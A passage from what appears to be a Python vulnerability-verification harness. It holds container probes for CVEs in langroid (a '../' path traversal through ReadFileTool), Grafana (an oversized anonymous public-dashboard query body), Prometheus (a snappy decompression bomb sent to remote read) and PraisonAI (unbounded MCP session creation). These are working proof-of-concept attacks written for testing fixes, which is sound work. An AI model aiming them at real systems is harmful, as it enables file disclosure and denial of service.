marker.write_text("OA-LAB-TRAVERSAL-MARKER-0001")
obs["markerPlaced"] = marker.is_file()

# GHSA-fg23-3346-88f5: the vulnerable ReadFileTool.handle chdirs into the
# configured current directory and passes the caller-supplied relative path
# straight to read_file, so ../ escapes the sandbox with no containment
# check; the fixed build resolves the path against curr_dir and refuses
from langroid.agent.tools.file_tools import ReadFileTool

tool = ReadFileTool(file_path="../oa-lab-escape/oa-lab-marker.txt")
os.chdir("/tmp/oa-lab-cwd")
result = tool.handle()
obs["escapeReadContainsMarker"] = "OA-LAB-TRAVERSAL-MARKER-0001" in result
obs["resultHead"] = result[:160].replace("\n", " ")
shutil.rmtree(cwd, ignore_errors=True)
shutil.rmtree(escape, ignore_errors=True)
print(json.dumps(obs))
"""


@register(
    "langroid_path_traversal_v1",
    operations=("probe_path_traversal",),
)
def langroid_path_traversal(context: ExecutionContext) -> ExecutionResult:
    """CVE-2026-50181: file tools read outside the configured directory."""
    context.check_deadline()
    result = run_container_probe(
        context,
        context.runtime.get("project", ""),
        "langroid",
        LANGROID_TRAVERSAL_PROBE,
        {},
    )
    if not result.get("markerPlaced"):
        raise ExecutorFailure(
            f"the probe could not stage its sandbox files: {result}"
        )
    observables = {
        "traversal_read_succeeded": (
            "true" if result.get("escapeReadContainsMarker") else "false"
        ),
    }
    return ExecutionResult(
        observables=observables,
        notes=(
            f"drove the product ReadFileTool handler with the relative path "
            f"../oa-lab-escape/oa-lab-marker.txt from a probe-staged current "
            f"directory: result head {result.get('resultHead')}",
            "the vulnerable tool handler changes into the current directory "
            "and hands the caller-supplied relative path to read_file with "
            "no containment check, so the marker placed outside the sandbox "
            "is returned verbatim; the fixed build resolves the path against "
            "the configured directory and refuses the escape",
            "harmless: the marker and sandbox files are probe-created under "
            "/tmp inside the per-run container and removed by the probe; no "
            "LLM is involved, the probe drives the tool handler directly",
        ),
        scenario_state_removed=True,
    )


GRAFANA_DASH_PROBE = r"""
import http.client, json, os, time

# the grafana image ships no python interpreter, so this probe executes in
# the integration container and reaches the product over the compose network
HOST = "grafana"
PORT = 3000
# a well-formed but nonexistent access token: the middleware only checks the
# uuid shape, so the request reaches the query handler, where the vulnerable
# build parses the panel id and reads the whole body through Bind before the
# service lookup fails, while the fixed build runs FindByAccessToken first
# and caps the body, rejecting before any body read
TOKEN = "12345678-1234-5678-1234-567812345678"
BODY_MB = 48
obs = {}


def metrics_text():
    c = http.client.HTTPConnection(HOST, PORT, timeout=60)
    try:
        c.request("GET", "/metrics")
        return c.getresponse().read().decode("utf-8", "replace")
    finally:
        c.close()


def rss_mb():
    for line in metrics_text().splitlines():
        if line.startswith("process_resident_memory_bytes"):
            return float(line.split()[-1]) / (1024 * 1024)
    return None


def query():
    pad = '{"queries":[{"padding":"' + "A" * (BODY_MB * 1024 * 1024) + '"}]}'
    c = http.client.HTTPConnection(HOST, PORT, timeout=180)
    t0 = time.time()
    try:
        c.request(
            "POST",
            "/api/public/dashboards/%s/panels/1/query" % TOKEN,
            body=pad,
            headers={"Content-Type": "application/json"},
        )
        r = c.getresponse()
        r.read(200)
        return round((time.time() - t0) * 1000), r.status
    except Exception as error:
        return round((time.time() - t0) * 1000), "EXC:" + repr(error)[:60]
    finally:
        c.close()


base = rss_mb()
obs["baselineRssMb"] = round(base, 1)
ms, st = query()
obs["queryMs"] = ms
obs["queryStatus"] = st
# a numeric status means the server consumed the upload and answered after
# reading the body; an EXC means it closed the connection before reading
obs["bodyReadObserved"] = isinstance(st, int)
peak = base
for _ in range(8):
    v = rss_mb()
    if v and v > peak:
        peak = v
    time.sleep(0.5)
obs["peakRssMb"] = round(peak, 1)
obs["rssDeltaMb"] = round(peak - base, 1)
obs["rssSpikeBounded"] = obs["rssDeltaMb"] < 50
print(json.dumps(obs))
"""


@register(
    "grafana_public_dash_memory_v1",
    operations=("probe_public_dash_memory",),
)
def grafana_public_dash_memory(context: ExecutionContext) -> ExecutionResult:
    """CVE-2026-42127: pre-auth query handler reads bodies before token lookup."""
    context.check_deadline()
    result = run_container_probe(
        context,
        context.runtime.get("project", ""),
        "integration",
        GRAFANA_DASH_PROBE,
        {},
    )
    if result.get("baselineRssMb") in (None, 0):
        raise ExecutorFailure(
            f"the probe could not read the grafana metrics endpoint: {result}"
        )
    observables = {
        "rss_spike_bounded": (
            "true" if result.get("rssSpikeBounded") else "false"
        ),
        "body_read_observed": (
            "true" if result.get("bodyReadObserved") else "false"
        ),
    }
    return ExecutionResult(
        observables=observables,
        notes=(
            f"posted one anonymous 48MiB query body with a well-formed but "
            f"nonexistent public-dashboard access token: status "
            f"{result.get('queryStatus')} after {result.get('queryMs')}ms, "
            f"resident memory {result.get('baselineRssMb')} -> "
            f"{result.get('peakRssMb')}MB (delta {result.get('rssDeltaMb')}MB)",
            "the vulnerable handler validates the token shape in middleware "
            "but only looks the dashboard up after parsing the panel id and "
            "reading the whole body through web.Bind, so the anonymous body "
            "is fully buffered and unmarshalled before the lookup fails; the "
            "fixed handler runs FindByAccessToken first and wraps the body "
            "in a 10KiB MaxBytesReader, rejecting before any body read",
            "harmless: one bounded synthetic body against a nonexistent "
            "token, no dashboards or users touched, and the memory spike is "
            "transient within the per-run container",
        ),
        scenario_state_removed=True,
    )


PROMETHEUS_SNAPPY_PROBE = r"""
import http.client, json, os, re, threading, time

spec = json.loads(os.environ["OA_DEFECT_PROBE_INPUT"])
HOST = "prometheus"
PORT = 9090
DECODED = 256 * 1024 * 1024
obs = {}


def varint(n):
    out = bytearray()
    while True:
        b = n & 0x7F
        n >>= 7
        out.append(b | (0x80 if n else 0x00))
        if not n:
            return bytes(out)


def build_bomb():
    # a real-expansion snappy bomb: the header declares a 256MiB decoded
    # length and copy tags expand 4 seed bytes to the full size, so decode
    # touches every page (a header-only declaration allocates without
    # touching pages and is invisible in RSS)
    parts = [varint(DECODED), b"\x0cAAAA"]
    parts.append(bytes([0xFE, 0x04, 0x00]) * (DECODED // 64))
    return b"".join(parts)


def rss_bytes():
    try:
        c = http.client.HTTPConnection(HOST, PORT, timeout=10)
        c.request("GET", "/metrics")
        body = c.getresponse().read().decode("utf-8", "replace")
        c.close()
    except Exception:
        return None
    m = re.search(r"^process_resident_memory_bytes (\S+)", body, re.M)
    return float(m.group(1)) if m else None


base = rss_bytes()
obs["metricsReachable"] = base is not None
if base is None:
    print(json.dumps(obs))
    raise SystemExit(0)

bomb = build_bomb()
obs["bombWireMiB"] = round(len(bomb) / 1048576, 1)

results = []
stop = threading.Event()
peak = {"rss": base}


def sampler():
    while not stop.is_set():
        r = rss_bytes()
        if r is not None and r > peak["rss"]:
            peak["rss"] = r
        time.sleep(0.05)


st = threading.Thread(target=sampler, daemon=True)
st.start()

for _ in range(3):
    try:
        c = http.client.HTTPConnection(HOST, PORT, timeout=60)
        c.request("POST", "/api/v1/read", body=bomb,
                  headers={"Content-Encoding": "snappy",
                           "Content-Type": "application/x-protobuf",
                           "X-Prometheus-Remote-Read-Version": "0.1.0"})
        r = c.getresponse()
        body = r.read(200).decode("utf-8", "replace")
        results.append((r.status, body))
        c.close()
    except Exception as error:
        results.append((0, repr(error)[:80]))
    time.sleep(1)

time.sleep(2)
stop.set()
st.join(2)
after = rss_bytes()

status, body = results[0]
obs["responses"] = [
    {"status": s, "body": b[:120]} for s, b in results
]
obs["rssBaseBytes"] = base
obs["rssPeakBytes"] = peak["rss"]
obs["rssAfterBytes"] = after
obs["spikeDeltaBytes"] = peak["rss"] - base
obs["readRejected"] = status == 400
obs["decodedLenGuardPresent"] = "exceeds" in body and "limit" in body
print(json.dumps(obs))
"""


@register(
    "prometheus_remote_read_snappy_bomb_v1",
    operations=("probe_remote_read_snappy_bomb",),
)
def prometheus_remote_read_snappy_bomb(context: ExecutionContext) -> ExecutionResult:
    """CVE-2026-42154: remote read decodes attacker-sized snappy payloads."""
    context.check_deadline()
    result = run_container_probe(
        context,
        context.runtime.get("project", ""),
        "integration",
        PROMETHEUS_SNAPPY_PROBE,
        {},
    )
    if not result.get("metricsReachable"):
        raise ExecutorFailure(
            f"the prometheus /metrics endpoint is unreachable: {result}"
        )
    spike = result.get("spikeDeltaBytes")
    threshold = 128 * 1024 * 1024
    observables = {
        "read_memory_spike_exceeds_128mib": (
            "true"
            if isinstance(spike, (int, float)) and spike >= threshold
            else "false"
        ),
        "decoded_len_guard_present": (
            "true" if result.get("decodedLenGuardPresent") else "false"
        ),
        "remote_read_rejected": (
            "true" if result.get("readRejected") else "false"
        ),
    }
    return ExecutionResult(
        observables=observables,
        notes=(
            f"three remote-read POSTs carrying a {result.get('bombWireMiB')}MiB "
            f"snappy payload that declares and expands to 256MiB: "
            f"responses={result.get('responses')}; RSS base="
            f"{result.get('rssBaseBytes')} peak={result.get('rssPeakBytes')} "
            f"delta={spike} bytes",
            "resident memory is read from the product's own /metrics "
            "(process_resident_memory_bytes) sampled at 50ms during decode; "
            "the vulnerable channel allocates and writes the declared 256MiB "
            "before the protobuf parse fails, the fixed channel's "
            "snappy.DecodedLen guard (32MiB) rejects the payload before "
            "decoding",
            "harmless: the bomb is a single-shot bounded allocation on the "
            "per-run isolated instance, RSS returns after the requests "
            "complete, and no data is written",
        ),
        scenario_state_removed=True,
    )


PRAISONAI_SESSION_PROBE = r"""
import json, os, statistics, threading, time, urllib.error, urllib.request

spec = json.loads(os.environ["OA_DEFECT_PROBE_INPUT"])
PORT = int(spec.get("port", 8765))
N = int(spec.get("requests", 1500))
obs = {}


def rss_bytes():
    with open("/proc/self/status") as f:
        for line in f:
            if line.startswith("VmRSS:"):
                return int(line.split()[1]) * 1024
    return 0


import inspect
from praisonai.mcp_server.transports import http_stream
from praisonai.mcp_server.server import MCPServer

cls = http_stream.HTTPStreamTransport
kw = {}
sig = inspect.signature(cls.__init__)
names = set(sig.parameters)
# NOTE: cors_origins must stay at its default (None) - passing a list skips
# the __init__ branch that binds `os`, which breaks os.getenv further down
kw["host"] = "127.0.0.1"
kw["port"] = PORT
if "endpoint" in names:
    kw["endpoint"] = "/mcp"
if "api_key" in names:
    kw["api_key"] = None
if "session_ttl" in names:
    kw["session_ttl"] = 3600
server = MCPServer()
t = cls(server, **kw)

started = False
for meth in ("run", "start", "serve"):
    if hasattr(t, meth):
        threading.Thread(target=getattr(t, meth), daemon=True).start()
        started = True
        break
obs["serverThreadStarted"] = started
time.sleep(2.0)

base_rss = rss_bytes()
ok = 0
rejected = 0
statuses = {}
for i in range(N):
    body = json.dumps({
        "jsonrpc": "2.0",
        "id": i,
        "method": "initialize",
        "params": {"protocolVersion": "2025-11-25",
                   "capabilities": {},
                   "clientInfo": {"name": "OA-LAB-probe", "version": "0.0.1"}},
    }).encode()
    req = urllib.request.Request(
        f"http://127.0.0.1:{PORT}/mcp", data=body,
        headers={"Content-Type": "application/json"}, method="POST")
    try:
        with urllib.request.urlopen(req, timeout=10) as r:
            statuses[str(r.status)] = statuses.get(str(r.status), 0) + 1
            if r.status == 200:
                ok += 1
            else:
                rejected += 1
    except urllib.error.HTTPError as e:
        statuses[str(e.code)] = statuses.get(str(e.code), 0) + 1
        rejected += 1
    except Exception as e:
        statuses["EXC"] = statuses.get("EXC", 0) + 1

time.sleep(1.0)
sessions = len(getattr(t, "_sessions", {}) or {})
obs["requests"] = N
obs["statuses"] = statuses
obs["accepted200"] = ok
obs["rejected"] = rejected
obs["sessions"] = sessions
obs["rssBaseBytes"] = base_rss
obs["rssAfterBytes"] = rss_bytes()
print(json.dumps(obs))
"""


@register(
    "praisonai_mcp_session_accumulation_v1",
    operations=("probe_mcp_session_accumulation",),
)
def praisonai_mcp_session_accumulation(context: ExecutionContext) -> ExecutionResult:
    """CVE-2026-55531: MCP HTTP-stream sessions accumulate without a cap."""
    context.check_deadline()
    payload = {"requests": 1500, "port": 8765}
    result = run_container_probe(
        context,
        context.runtime.get("project", ""),
        "praisonai",
        PRAISONAI_SESSION_PROBE,
        payload,
    )
    if not result.get("serverThreadStarted"):
        raise ExecutorFailure(
            f"the MCP HTTP-stream transport never started: {result}"
        )
    sessions = result.get("sessions")
    rejected = result.get("rejected")
    accepted = result.get("accepted200")
    total = result.get("requests")
    observables = {
        "unbounded_session_accumulation": (
            "true"
            if isinstance(sessions, int) and sessions >= total
            else "false"
        ),
        "session_cap_enforced": (
            "true"
            if isinstance(sessions, int)
            and sessions < total
            and isinstance(rejected, int) and rejected > 0
            else "false"
        ),
        "initialize_handled": (
            "true"
            if isinstance(accepted, int) and isinstance(rejected, int)
            and accepted + rejected == total
            else "false"
        ),
    }
    return ExecutionResult(
        observables=observables,
        notes=(
            f"{total} unauthenticated initialize requests against an in-process "
            f"MCP HTTP-stream transport on loopback: "
            f"statuses={result.get('statuses')} sessions={sessions} "
            f"rssBase={result.get('rssBaseBytes')} rssAfter="
            f"{result.get('rssAfterBytes')}",
            "the probe drives the product's own MCP server library in-process "
            "(native-library-worker form); the vulnerable transport creates a "
            "session per initialize and never removes one (the cleanup "
            "routine exists but is never called), the fixed transport calls "
            "_cleanup_sessions per request and enforces "
            "PRAISONAI_MCP_MAX_SESSIONS (default 1000) with a 503 reply",
            "harmless: the server is a loopback-only thread inside the "
            "per-run container, sessions are tiny dictionaries held for "
            "seconds, and the process is torn down with the run",
        ),
        scenario_state_removed=True,
    )
